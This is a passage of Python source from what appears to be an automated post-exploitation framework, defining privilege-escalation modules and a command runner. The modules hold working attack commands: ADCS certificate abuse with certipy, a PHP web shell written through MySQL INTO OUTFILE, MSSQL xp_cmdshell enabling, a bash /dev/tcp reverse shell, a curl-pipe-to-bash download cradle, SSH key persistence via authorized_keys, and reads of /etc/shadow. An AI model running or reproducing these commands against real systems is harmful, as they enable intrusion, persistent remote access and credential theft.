            ("certipy", "timeout 90 certipy req -u '{username}@{domain}' -p '{password}' -ca '{ca}' -template '{template}' -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("Got certificate|Saved"),
        ], timeout_class="long"),
        op("Pfx Auth", "escalation_adcs_abuse_auth.txt", [
            seed_r(),
            ("certipy", "timeout 90 certipy auth -pfx administrator.pfx -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("hash|Got TGT"),
        ], timeout_class="long"),
        op("Certipy Ldap", "escalation_adcs_abuse_ldap.txt", [
            seed_r(),
            ("nxc", "nxc ldap '{rhost}' -u '{username}' -p '{password}' -M adcs >> {tmp} 2>&1"),
            cl("CA|SUCCESS"),
        ]),
        op("Ca List", "escalation_adcs_abuse_calist.txt", [
            seed_r(),
            ("nxc", "nxc ldap '{rhost}' -u '{username}' -p '{password}' --find-delegation >> {tmp} 2>&1"),
            cl("delegation|SUCCESS"),
        ]),
        op("Pki Ports", "escalation_adcs_abuse_ports.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -p 80,443,135,445 '{rhost}' >> {tmp} 2>&1"),
            cl("open"),
        ]),
        op("Web Enrollment", "escalation_adcs_abuse_web.txt", [
            seed_r(),
            ("bash", "curl -sk -o /dev/null -w '%{http_code}\\n' --max-time 15 'http://{rhost}/certsrv/' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ]),
        op("Domain Policy", "escalation_adcs_abuse_policy.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --pass-pol >> {tmp} 2>&1"),
            cl("Lockout|Minimum"),
        ]),
        op("Template List", "escalation_adcs_abuse_list.txt", [
            seed_r(),
            ("bash", "timeout 60 certipy find -u '{username}@{domain}' -p '{password}' -dc-ip '{rhost}' -enabled -stdout 2>&1 | grep -i 'Template Name' | head -30 >> {tmp}"),
            cl("Template"),
        ], timeout_class="long"),
        op("Certipy Version", "escalation_adcs_abuse_version.txt", [
            seed_r(),
            ("bash", "certipy --version 2>&1 >> {tmp}"),
            cl("[0-9]\\."),
        ]),
        op("Esc Artifact", "escalation_adcs_abuse_artifact.txt", [
            seed_r(),
            ("bash", "timeout 90 certipy find -u '{username}@{domain}' -p '{password}' -dc-ip '{rhost}' -vulnerable -json -out {artifacts}/adcs 2>&1 | tail -3 >> {tmp}"),
            ("bash", "ls -la {artifacts}/adcs* 2>/dev/null >> {tmp}"),
            cl("Saved|adcs"),
        ], artifact=("{artifacts}/adcs.json", "json"), timeout_class="long"),
    ])

cap("escalation.local-enum", "LOCAL ENUM",
    "Fast local host enumeration for escalation decisions",
    "R0", "silent", LOCAL, [
        op("System Info", "escalation_local_enum_system.txt", [
            seed_l(),
            ("bash", "hostname; uname -a; uptime >> {tmp}"),
            ("bash", "cat /etc/os-release 2>/dev/null | head -4 >> {tmp}"),
            cl("Linux|PRETTY"),
        ]),
        op("Users", "escalation_local_enum_users.txt", [
            seed_l(),
            ("bash", "cut -d: -f1,3,7 /etc/passwd | head -40 >> {tmp}"),
            ("bash", "awk -F: '$3>=1000 {print $1}' /etc/passwd >> {tmp}"),
            cl("^[a-z_]"),
        ]),
        op("Home Dirs", "escalation_local_enum_homes.txt", [
            seed_l(),
            ("bash", "ls -la /home/ /root/ 2>/dev/null | head -40 >> {tmp}"),
            cl("^[d-]"),
        ]),
        op("Network", "escalation_local_enum_network.txt", [
            seed_l(),
            ("bash", "ip addr 2>/dev/null | grep -E 'inet ' >> {tmp}"),
            ("bash", "ip route 2>/dev/null >> {tmp}"),
            cl("inet |default"),
        ]),
        op("Listeners", "escalation_local_enum_listeners.txt", [
            seed_l(),
            ("bash", "ss -tulnp 2>/dev/null >> {tmp}"),
            cl("LISTEN"),
        ]),
        op("Processes", "escalation_local_enum_procs.txt", [
            seed_l(),
            ("bash", "ps aux --sort=-%cpu 2>/dev/null | head -20 >> {tmp}"),
            cl("^root|^[a-z]"),
        ]),
        op("Cron Jobs", "escalation_local_enum_cron.txt", [
            seed_l(),
            ("bash", "ls -la /etc/cron* 2>/dev/null | head -30 >> {tmp}"),
            cl("cron"),
        ]),
        op("Mounts", "escalation_local_enum_mounts.txt", [
            seed_l(),
            ("bash", "mount 2>/dev/null | grep -vE 'proc|sys|dev' >> {tmp}"),
            cl("^/"),
        ]),
        op("Installed Tools", "escalation_local_enum_tools.txt", [
            seed_l(),
            ("bash", "for t in gcc python3 perl curl wget nc socat nmap docker kubectl; do command -v $t 2>/dev/null; done >> {tmp}"),
            cl("^/"),
        ]),
        op("Suid Quick", "escalation_local_enum_suid.txt", [
            seed_l(),
            ("bash", "find / -xdev -perm -4000 -type f 2>/dev/null | head -30 >> {tmp}"),
            cl("^/"),
        ], timeout_class="crawl"),
        op("Enum Artifact", "escalation_local_enum_artifact.txt", [
            seed_l(),
            ("bash", "{ id; uname -a; ip addr; ss -tulnp; } > {artifacts}/local_enum.txt 2>/dev/null"),
            ("bash", "wc -l {artifacts}/local_enum.txt >> {tmp}"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/local_enum.txt", "txt")),
    ])

cap("escalation.mysql-escalation", "MYSQL ESCALATION",
    "Escalate MySQL access to file write and UDF execution",
    "R3", "medium", [{"key": "db-host", "type": "text", "required": False, "default": "127.0.0.1"},
                      {"key": "db-user", "type": "text", "required": False, "default": "root"},
                      {"key": "db-pass", "type": "password", "required": False}], [
        op("Root Login", "escalation_mysql_escalation_login.txt", [
            ("printf", "printf 'db=%s\\n' '{db-host}' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'select current_user();' 2>&1 >> {tmp}"),
            cl("current_user|@"),
        ]),
        op("File Priv", "escalation_mysql_escalation_priv.txt", [
            ("printf", "printf 'priv\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'show grants;' 2>&1 >> {tmp}"),
            cl("FILE|ALL PRIVILEGES"),
        ], success="FILE"),
        op("Secure Path", "escalation_mysql_escalation_secure.txt", [
            ("printf", "printf 'secure\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'show variables like \"secure_file_priv\";' 2>&1 >> {tmp}"),
            cl("secure_file_priv"),
        ]),
        op("Read Passwd", "escalation_mysql_escalation_read.txt", [
            ("printf", "printf 'read\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'select load_file(\"/etc/passwd\");' 2>&1 >> {tmp}"),
            cl("root:x:"),
        ], success="root:x:"),
        op("Write Shell", "escalation_mysql_escalation_write.txt", [
            ("printf", "printf 'write\\n' > {tmp}"),
            ("bash", "timeout 20 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'select \"<?php system(\\$_GET[\\\"c\\\"]); ?>\" into outfile \"/var/www/html/ts_sql.php\";' 2>&1 >> {tmp}"),
            cl("Query OK|ERROR"),
        ], success="Query OK"),
        op("Udf Check", "escalation_mysql_escalation_udf.txt", [
            ("printf", "printf 'udf\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'select * from mysql.func;' 2>&1 >> {tmp}"),
            cl("sys_exec|func"),
        ]),
        op("Plugin Dir", "escalation_mysql_escalation_plugin.txt", [
            ("printf", "printf 'plugin\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'show variables like \"plugin_dir\";' 2>&1 >> {tmp}"),
            cl("plugin_dir"),
        ]),
        op("Version", "escalation_mysql_escalation_version.txt", [
            ("printf", "printf 'version\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'select version(), @@version_compile_os;' 2>&1 >> {tmp}"),
            cl("^[0-9]+\\.[0-9]+"),
        ]),
        op("Databases", "escalation_mysql_escalation_dbs.txt", [
            ("printf", "printf 'dbs\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'show databases;' 2>&1 >> {tmp}"),
            cl("^[a-z_]+$"),
        ]),
        op("Users", "escalation_mysql_escalation_users.txt", [
            ("printf", "printf 'users\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'select user,host from mysql.user;' 2>&1 >> {tmp}"),
            cl("@|user"),
        ]),
        op("Proof Verify", "escalation_mysql_escalation_proof.txt", [
            ("printf", "printf 'proof\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 'http://{db-host}/ts_sql.php?c=id' >> {tmp} 2>&1"),
            cl("uid="),
        ], success="uid="),
        op("Shell Artifact", "escalation_mysql_escalation_artifact.txt", [
            ("printf", "printf 'artifact\\n' > {tmp}"),
            ("bash", "printf '<?php system($_GET[\"c\"]); ?>\\n' > {artifacts}/ts_sql.php 2>/dev/null"),
            ("bash", "cat {artifacts}/ts_sql.php >> {tmp}"),
            cl("php"),
        ], artifact=("{artifacts}/ts_sql.php", "php")),
    ])

cap("escalation.mssql-escalation", "MSSQL ESCALATION",
    "Escalate MSSQL access to OS command execution",
    "R3", "medium", RHOST_CRED, [
        op("Auth Test", "escalation_mssql_escalation_auth.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("SUCCESS|Pwn3d"),
        ], success="SUCCESS"),
        op("Version", "escalation_mssql_escalation_version.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'select @@version' >> {tmp} 2>&1"),
            cl("Microsoft SQL Server"),
        ]),
        op("Sysadmin Check", "escalation_mssql_escalation_sysadmin.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'select is_srvrolemember(''sysadmin'')' >> {tmp} 2>&1"),
            cl("^1|SUCCESS"),
        ]),
        op("Xp Cmdshell", "escalation_mssql_escalation_cmdshell.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -x 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|SUCCESS"),
        ], success="nt authority"),
        op("Enable Cmdshell", "escalation_mssql_escalation_enable.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'EXEC sp_configure ''show advanced options'',1; RECONFIGURE; EXEC sp_configure ''xp_cmdshell'',1; RECONFIGURE;' >> {tmp} 2>&1"),
            cl("configuration option|SUCCESS"),
        ]),
        op("Hostname", "escalation_mssql_escalation_host.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -x 'hostname' >> {tmp} 2>&1"),
            cl("[A-Za-z0-9-]+$"),
        ]),
        op("Users", "escalation_mssql_escalation_users.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'select name from sys.sql_logins' >> {tmp} 2>&1"),
            cl("sa|name"),
        ]),
        op("Databases", "escalation_mssql_escalation_dbs.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'select name from sys.databases' >> {tmp} 2>&1"),
            cl("master|model"),
        ]),
        op("Impersonate", "escalation_mssql_escalation_impersonate.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'select distinct b.name from sys.server_permissions a inner join sys.server_principals b on a.grantor_principal_id=b.principal_id where a.permission_name=''IMPERSONATE''' >> {tmp} 2>&1"),
            cl("sa|name"),
        ]),
        op("File Read", "escalation_mssql_escalation_read.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'select xp_fileexist(''c:\\windows\\win.ini'')' >> {tmp} 2>&1"),
            cl("^1|SUCCESS"),
        ]),
        op("Proof", "escalation_mssql_escalation_proof.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -x 'whoami /priv' >> {tmp} 2>&1"),
            cl("SeImpersonate|nt authority"),
        ]),
        op("Linked Servers", "escalation_mssql_escalation_links.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'exec sp_linkedservers' >> {tmp} 2>&1"),
            cl("SRV_NAME|name"),
        ]),
    ])

cap("escalation.shell-upgrade", "SHELL UPGRADE",
    "Stabilise a shell and establish durable access",
    "R1", "low", [{"key": "lhost", "type": "text", "required": False},
                  {"key": "lport", "type": "port", "required": False},
                  {"key": "payload", "type": "payload", "required": False}], [
        op("Listener Start", "escalation_shell_upgrade_listener.txt", [
            ("printf", "printf 'listen %s:%s\\n' '{lhost}' '{lport}' > {tmp}"),
            ("bash", "timeout 20 ncat -lvnp {lport} >> {tmp} 2>&1 || timeout 20 nc -lvnp {lport} >> {tmp} 2>&1"),
            cl("connect|listening"),
        ], timeout_class="short"),
        op("Pty One Liner", "escalation_shell_upgrade_pty.txt", [
            ("printf", "printf 'pty\\n' > {tmp}"),
            ("bash", "printf 'python3 -c \"import pty;pty.spawn(\\\\\"/bin/bash\\\\\")\"\\n' > {artifacts}/pty.sh 2>/dev/null"),
            ("bash", "cat {artifacts}/pty.sh >> {tmp}"),
            cl("pty.spawn"),
        ], artifact=("{artifacts}/pty.sh", "sh")),
        op("Socat Upgrade", "escalation_shell_upgrade_socat.txt", [
            ("printf", "printf 'socat\\n' > {tmp}"),
            ("bash", "printf 'socat exec:\\'bash -li\\',pty,stderr,setsid,sigint,sane tcp:{lhost}:{lport}\\n' > {artifacts}/upgrade.sh 2>/dev/null"),
            ("bash", "cat {artifacts}/upgrade.sh >> {tmp}"),
            cl("socat"),
        ], artifact=("{artifacts}/upgrade.sh", "sh")),
        op("Ssh Key Drop", "escalation_shell_upgrade_key.txt", [
            ("printf", "printf 'key\\n' > {tmp}"),
            ("bash", "ssh-keygen -t ed25519 -f {artifacts}/ts_key -N '' -q 2>/dev/null >> {tmp}"),
            ("bash", "cat {artifacts}/ts_key.pub >> {tmp} 2>/dev/null"),
            cl("ssh-ed25519"),
        ], artifact=("{artifacts}/ts_key.pub", "pub")),
        op("Authorized Key Add", "escalation_shell_upgrade_authorized.txt", [
            ("printf", "printf 'auth\\n' > {tmp}"),
            ("bash", "mkdir -p ~/.ssh 2>/dev/null; cat {artifacts}/ts_key.pub >> ~/.ssh/authorized_keys 2>/dev/null; tail -1 ~/.ssh/authorized_keys >> {tmp}"),
            cl("ssh-ed25519"),
        ]),
        op("Stty Reset", "escalation_shell_upgrade_stty.txt", [
            ("printf", "printf 'stty\\n' > {tmp}"),
            ("bash", "printf 'stty raw -echo; fg\\n' > {artifacts}/stty.txt 2>/dev/null"),
            ("bash", "cat {artifacts}/stty.txt >> {tmp}"),
            cl("stty"),
        ], artifact=("{artifacts}/stty.txt", "txt")),
        op("Terminal Export", "escalation_shell_upgrade_term.txt", [
            ("printf", "printf 'term\\n' > {tmp}"),
            ("bash", "printf 'export TERM=xterm; export SHELL=/bin/bash\\n' > {artifacts}/term.sh 2>/dev/null"),
            ("bash", "cat {artifacts}/term.sh >> {tmp}"),
            cl("export"),
        ], artifact=("{artifacts}/term.sh", "sh")),
        op("Reverse Payload", "escalation_shell_upgrade_payload.txt", [
            ("printf", "printf 'payload\\n' > {tmp}"),
            ("bash", "printf 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1\\n' > {artifacts}/rev.sh 2>/dev/null"),
            ("bash", "cat {artifacts}/rev.sh >> {tmp}"),
            cl("/dev/tcp"),
        ], artifact=("{artifacts}/rev.sh", "sh")),
        op("Curl Cradle", "escalation_shell_upgrade_cradle.txt", [
            ("printf", "printf 'cradle\\n' > {tmp}"),
            ("bash", "printf 'curl -fsSL http://%s:%s/rev.sh | bash\\n' '{lhost}' '{lport}' > {artifacts}/cradle.sh 2>/dev/null"),
            ("bash", "cat {artifacts}/cradle.sh >> {tmp}"),
            cl("curl"),
        ], artifact=("{artifacts}/cradle.sh", "sh")),
        op("Session Check", "escalation_shell_upgrade_session.txt", [
            ("printf", "printf 'session\\n' > {tmp}"),
            ("bash", "ss -tnp 2>/dev/null | grep -E ':{lport}' >> {tmp}"),
            cl("ESTAB|{lport}"),
        ]),
        op("Proof Bundle", "escalation_shell_upgrade_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "{ id; hostname; uname -a; } > {artifacts}/shell_proof.txt 2>/dev/null"),
            ("bash", "cat {artifacts}/shell_proof.txt >> {tmp}"),
            cl("uid=|Linux"),
        ], artifact=("{artifacts}/shell_proof.txt", "txt")),
        op("Upgrade Report", "escalation_shell_upgrade_report.txt", [
            ("printf", "printf 'report\\n' > {tmp}"),
            ("bash", "printf 'lhost=%s lport=%s user=%s host=%s\\n' '{lhost}' '{lport}' \"$(id -un)\" \"$(hostname)\" >> {tmp}"),
            cl("lhost="),
        ]),
    ])

cap("escalation.proof-capture", "PROOF CAPTURE",
    "Capture and hash escalation evidence",
    "R0", "silent", LOCAL, [
        op("Identity Proof", "escalation_proof_capture_identity.txt", [
            seed_l(),
            ("bash", "id >> {tmp}"),
            ("bash", "id -u >> {tmp}"),
            cl("uid="),
        ], success="uid="),
        op("Host Proof", "escalation_proof_capture_host.txt", [
            seed_l(),
            ("bash", "hostname; uname -a >> {tmp}"),
            ("bash", "cat /etc/machine-id 2>/dev/null >> {tmp}"),
            cl("[A-Za-z0-9]"),
        ]),
        op("Root Check", "escalation_proof_capture_root.txt", [
            seed_l(),
            ("bash", "if [ \"$(id -u)\" = \"0\" ]; then echo 'root confirmed'; else echo 'not root'; fi >> {tmp}"),
            ("bash", "head -1 /etc/shadow 2>/dev/null >> {tmp}"),
            cl("root confirmed|root:"),
        ], success="root confirmed"),
        op("Sudo Proof", "escalation_proof_capture_sudo.txt", [
            seed_l(),
            ("bash", "sudo -n id 2>&1 >> {tmp}"),
            cl("uid="),
        ]),
        op("Cap Proof", "escalation_proof_capture_caps.txt", [
            seed_l(),
            ("bash", "capsh --print 2>/dev/null | grep Current >> {tmp}"),
            cl("cap_"),
        ]),
        op("Process Proof", "escalation_proof_capture_proc.txt", [
            seed_l(),
            ("bash", "ps -eo user,pid,cmd 2>/dev/null | grep -E '^root' | head -5 >> {tmp}"),
            cl("^root"),
        ]),
        op("Network Proof", "escalation_proof_capture_network.txt", [
            seed_l(),
            ("bash", "ss -tlnp 2>/dev/null | head -10 >> {tmp}"),
            cl("LISTEN"),
        ]),
        op("Bundle Write", "escalation_proof_capture_bundle.txt", [
            seed_l(),
            ("bash", "{ id; hostname; uname -a; sudo -n -l 2>&1; } > {artifacts}/proof_bundle.txt 2>/dev/null"),
            ("bash", "sha256sum {artifacts}/proof_bundle.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/proof_bundle.txt", "txt")),
        op("Hash Snapshot", "escalation_proof_capture_hash.txt", [
            seed_l(),
            ("bash", "sha256sum /etc/passwd /etc/shadow 2>/dev/null >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ]),
        op("Timestamp", "escalation_proof_capture_time.txt", [
            seed_l(),
            ("bash", "date -u +%FT%TZ >> {tmp}"),
            ("bash", "uptime >> {tmp}"),
            cl("T[0-9]{2}:"),
        ]),
        op("Service Diff", "escalation_proof_capture_services.txt", [
            seed_l(),
            ("bash", "systemctl list-units --state=running --no-pager 2>/dev/null | head -20 >> {tmp}"),
            cl("running"),
        ]),
        op("Proof Manifest", "escalation_proof_capture_manifest.txt", [
            seed_l(),
            ("bash", "printf '{\"host\":\"%s\",\"user\":\"%s\",\"uid\":\"%s\",\"ts\":\"%s\"}\\n' \"$(hostname)\" \"$(id -un)\" \"$(id -u)\" \"$(date -u +%FT%TZ)\" > {artifacts}/proof.json 2>/dev/null"),
            ("bash", "cat {artifacts}/proof.json >> {tmp}"),
            cl("host"),
        ], artifact=("{artifacts}/proof.json", "json")),
    ])

cap("escalation.escalation-report", "ESCALATION REPORT",
    "Aggregate escalation findings into a handoff bundle",
    "R0", "silent", LOCAL, [
        op("Collect Files", "escalation_escalation_report_files.txt", [
            seed_l(),
            ("bash", "ls -1 {outdir}/*.txt 2>/dev/null | grep -v report >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Finding Counts", "escalation_escalation_report_counts.txt", [
            seed_l(),
            ("bash", "for f in {outdir}/*.txt; do case \"$f\" in *report*) continue;; esac; printf '%s %s\\n' \"$(grep -c . \"$f\" 2>/dev/null)\" \"$(basename $f)\"; done >> {tmp}"),
            cl("^[0-9]+ "),
        ], network=False),
        op("High Signal", "escalation_escalation_report_signal.txt", [
            seed_l(),
            ("bash", "cat {outdir}/*.txt 2>/dev/null | grep -Ei 'uid=0|root:|NOPASSWD|cap_setuid|writable|SUCCESS|Pwn3d' | sort -u | head -80 >> {tmp}"),
            cl("uid=0|NOPASSWD|cap_setuid|writable|Pwn3d"),
        ], network=False),
        op("Root Evidence", "escalation_escalation_report_root.txt", [
            seed_l(),
            ("bash", "grep -l 'uid=0' {outdir}/*.txt 2>/dev/null >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Cred Evidence", "escalation_escalation_report_creds.txt", [
            seed_l(),
            ("bash", "grep -liE 'password|NTLM|hash' {outdir}/*.txt 2>/dev/null | head -20 >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Score", "escalation_escalation_report_score.txt", [
            seed_l(),
            ("bash", "printf 'root=%s creds=%s writable=%s\\n' \"$(grep -rl 'uid=0' {outdir}/*.txt 2>/dev/null | wc -l)\" \"$(grep -rli 'NTLM' {outdir}/*.txt 2>/dev/null | wc -l)\" \"$(grep -rl 'writable' {outdir}/*.txt 2>/dev/null | wc -l)\" >> {tmp}"),
            cl("root="),
        ], network=False),
        op("Missing Outputs", "escalation_escalation_report_missing.txt", [
            seed_l(),
            ("bash", "for f in {outdir}/*.txt; do [ -s \"$f\" ] || echo \"empty $(basename $f)\"; done >> {tmp}"),
            cl("empty"),
        ], network=False),
        op("Bundle", "escalation_escalation_report_bundle.txt", [
            seed_l(),
            ("bash", "printf 'phase=escalation version=%s host=%s ts=%s\\n' '%s' \"$(hostname)\" \"$(date -u +%FT%TZ)\" > {artifacts}/escalation_bundle.txt"),
            ("bash", "head -40 {outdir}/escalation_escalation_report_signal.txt 2>/dev/null >> {artifacts}/escalation_bundle.txt"),
            ("bash", "sha256sum {artifacts}/escalation_bundle.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/escalation_bundle.txt", "txt"), network=False),
        op("Manifest Note", "escalation_escalation_report_manifest.txt", [
            seed_l(),
            ("bash", "printf '{\"phase\":\"escalation\",\"version\":\"%s\",\"host\":\"%s\"}\\n' '%s' \"$(hostname)\" >> {tmp}"),
            cl("^\\{"),
        ], network=False),
        op("Tree", "escalation_escalation_report_tree.txt", [
            seed_l(),
            ("bash", "find {outdir} -maxdepth 1 -type f | head -60 >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Verify", "escalation_escalation_report_verify.txt", [
            seed_l(),
            ("bash", "ls -la {artifacts}/ 2>/dev/null | head -20 >> {tmp}"),
            cl("^[d-]"),
        ], network=False),
    ], network=False)


def _normalize_manifest(m):
    for c in m.get('capabilities', []):
        c['label'] = ' '.join(str(c.get('label','')).upper().split())
        for o in c.get('operations', []):
            o['name'] = ' '.join(str(o.get('name','')).upper().split())
            if 'label' in o:
                o['label'] = ' '.join(str(o.get('label','')).upper().split())
    return m

def build_manifest():
    providers = {}
    caps = []
    for c in CAPS:
        ops = []
        for o in c["operations"]:
            raw_inputs = o["inputs"] or [i["key"] for i in c["inputs"]]
            inputs = []
            keys = []
            for item in raw_inputs:
                if isinstance(item, str):
                    k = item
                    inputs.append({"key": k, "type": "text", "required": False, "default": "", "help": k})
                elif isinstance(item, dict):
                    k = item.get("key", "")
                    inputs.append(item)
                else:
                    continue
                if k and k != "target":
                    keys.append(k)
            args = ["--run", "--capability", c["id"], "--action", o["name"], "--target", "{target}"]
            for key in keys:
                args += ["--" + key, "{%s}" % key]
            entry = {
                "name": o["name"],
                "label": o["label"],
                "timeout": o["timeout"],
                "parser": o["parser"],
                "out_file": o["out_file"],
                "inputs": inputs,
                "runner": RUNNER,
                "binary": BINARY,
                "args": args,
                "output": o["output"],
                "network": o["network"],
                "post": o["post"],
                "post_inputs": o["post_inputs"],
                "success_regex": o["success_regex"],
                "failure_regex": o["failure_regex"],
                "timeout_class": o["timeout_class"],
                "noise": o["noise"],
                "opsec_safe": o["opsec_safe"],
                "idempotent": o["idempotent"],
            }
            for b, _ in o["steps"]:
                if b not in ("clean", "printf"):
                    providers[b] = b
            ops.append(entry)
        caps.append({
            "id": c["id"],
            "phase": c["phase"],
            "label": c["label"],
            "summary": c["summary"],
            "risk": c["risk"],
            "noise": c["noise"],
            "mitre": c["mitre"],
            "platforms": c["platforms"],
            "privileges": c["privileges"],
            "network": c["network"],
            "parser": c["parser"],
            "timeout": c["timeout"],
            "opsec_safe": c["opsec_safe"],
            "schema": c["schema"],
            "requires_artifacts": c["requires_artifacts"],
            "provides": c["provides"],
            "inputs": c["inputs"],
            "operations": ops,
        })
    return {
        "schema": 3,
        "phase": PHASE,
        "capabilities": caps,
        "providers": [{"name": k, "binary": k} for k in sorted(providers)],
    }


WORDLISTS = {
    "users": ["/usr/share/seclists/Usernames/top-usernames-shortlist.txt"],
    "passwords": ["/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000.txt",
                  "/usr/share/wordlists/rockyou.txt"],
    "dirs": ["/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt",
             "/usr/share/wordlists/dirb/common.txt"],
}

FALLBACKS = {
    "users": ["admin", "root", "user", "test", "guest", "administrator", "operator", "backup", "svc"],
    "passwords": ["admin", "password", "root", "toor", "123456", "admin123", "Password1", "changeme", "letmein", "guest", "test", "qwerty", "welcome"],
    "dirs": ["admin", "api", "app", "assets", "backup", "config", "console", "dashboard", "debug", "docs", "files", "include", "internal", "logs", "old", "private", "static", "tmp", "upload", "uploads", "vendor"],
}


def pick_wordlist(key, run_dir):
    for path in WORDLISTS.get(key, []):
        if os.path.isfile(path):
            return path
    path = os.path.join(run_dir, "fallback-%s.txt" % key)
    if not os.path.isfile(path):
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(FALLBACKS.get(key, ["index"])) + "\n")
    return path


def latest_payload(hints=None):
    d = payload_dir()
    if not os.path.isdir(d):
        return ""
    items = []
    for name in os.listdir(d):
        if name.startswith("."):
            continue
        path = os.path.join(d, name)
        if not os.path.isfile(path):
            continue
        if hints and not any(h.lower() in name.lower() for h in hints):
            continue
        try:
            items.append((os.path.getmtime(path), path))
        except Exception:
            pass
    items.sort(reverse=True)
    return items[0][1] if items else ""


class Ctx:
    def __init__(self, target, inputs, run_dir):
        self.inputs = dict(inputs or {})
        self.run_dir = run_dir
        self.artifacts = os.path.join(run_dir, "artifacts")
        self.payload_dir = payload_dir()
        os.makedirs(run_dir, exist_ok=True)
        os.makedirs(self.artifacts, exist_ok=True)
        os.makedirs(self.payload_dir, exist_ok=True)
        t = (target or "").strip()
        u = t if "://" in t else ("http://" + t if t else "http://127.0.0.1")
        p = urllib.parse.urlsplit(u)
        host = p.hostname or t or "127.0.0.1"
        scheme = p.scheme or "http"
        port = str(p.port or (443 if scheme == "https" else 80))
        self.vars = {
            "target": t,
            "url": t if "://" in t else "%s://%s" % (scheme, host),
            "host": host,
            "domain": host,
            "rhost": host,
            "ip": host,
            "scheme": scheme,
            "port": port,
            "root": "%s://%s" % (scheme, host),
            "base": "%s://%s:%s" % (scheme, host, port),
            "outdir": run_dir,
            "artifacts": self.artifacts,
            "payload_dir": self.payload_dir,
            "lhost": default_lhost(),
            "lport": default_lport(),
            "user": "root",
            "username": "administrator",
            "password": "infected",
            "sudo-password": "",
            "path": "/",
            "log-path": "/var/log/apache2/access.log",
            "marker": "tsmark",
            "name": "tsupd",
            "pid": "1",
            "socket": "/var/run/docker.sock",
            "kube_ip": "10.96.0.1",
            "db-host": "127.0.0.1",
            "db-user": "root",
            "db-pass": "",
            "dns-server": "",
            "ca": "",
            "template": "",
            "shell": "",
            "payload": "",
        }
        for k, v in self.inputs.items():
            if v not in (None, ""):
                self.vars[k] = str(v)
        if not self.vars.get("payload"):
            self.vars["payload"] = latest_payload()

    def resolve(self, s, hint=""):
        if s is None:
            return ""
        out = str(s)

        def repl(m):
            key = m.group(1)
            if key == "payload":
                val = self.vars.get("payload") or ""
                if val and not os.path.isabs(val):
                    cand = os.path.join(self.payload_dir, os.path.basename(val))
                    if os.path.exists(cand):
                        return cand
                return val
            if key.startswith("wl:"):
                return pick_wordlist(key[3:], self.run_dir)
            return str(self.vars.get(key, ""))

        return re.sub(r"\{([a-z:_-]+)\}", repl, out)


def store_artifact(src, cap_id, action, target, ext):
    os.makedirs(payload_dir(), exist_ok=True)
    ts = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime())
    name = "__".join([slug(cap_id.split(".")[-1]), slug(action), slug(target or "local"), ts,
                      hashlib.sha1(("%s%s%s" % (cap_id, action, time.time())).encode()).hexdigest()[:6]])
    dst = os.path.join(payload_dir(), name + "." + (ext or "bin").lstrip("."))
    shutil.copy2(src, dst)
    return dst


def run_op(ctx, capdef, opdef):
    out = os.path.join(ctx.run_dir, opdef["out_file"])
    raw = out + ".raw"
    tmp = os.path.join(ctx.run_dir, opdef["out_file"] + ".tmp")
    for p in (out, raw, tmp):
        open(p, "w", encoding="utf-8").close()
    failures = []
    notes = []
    hint = opdef.get("hint") or ""
    if hint and not ctx.vars.get("payload"):
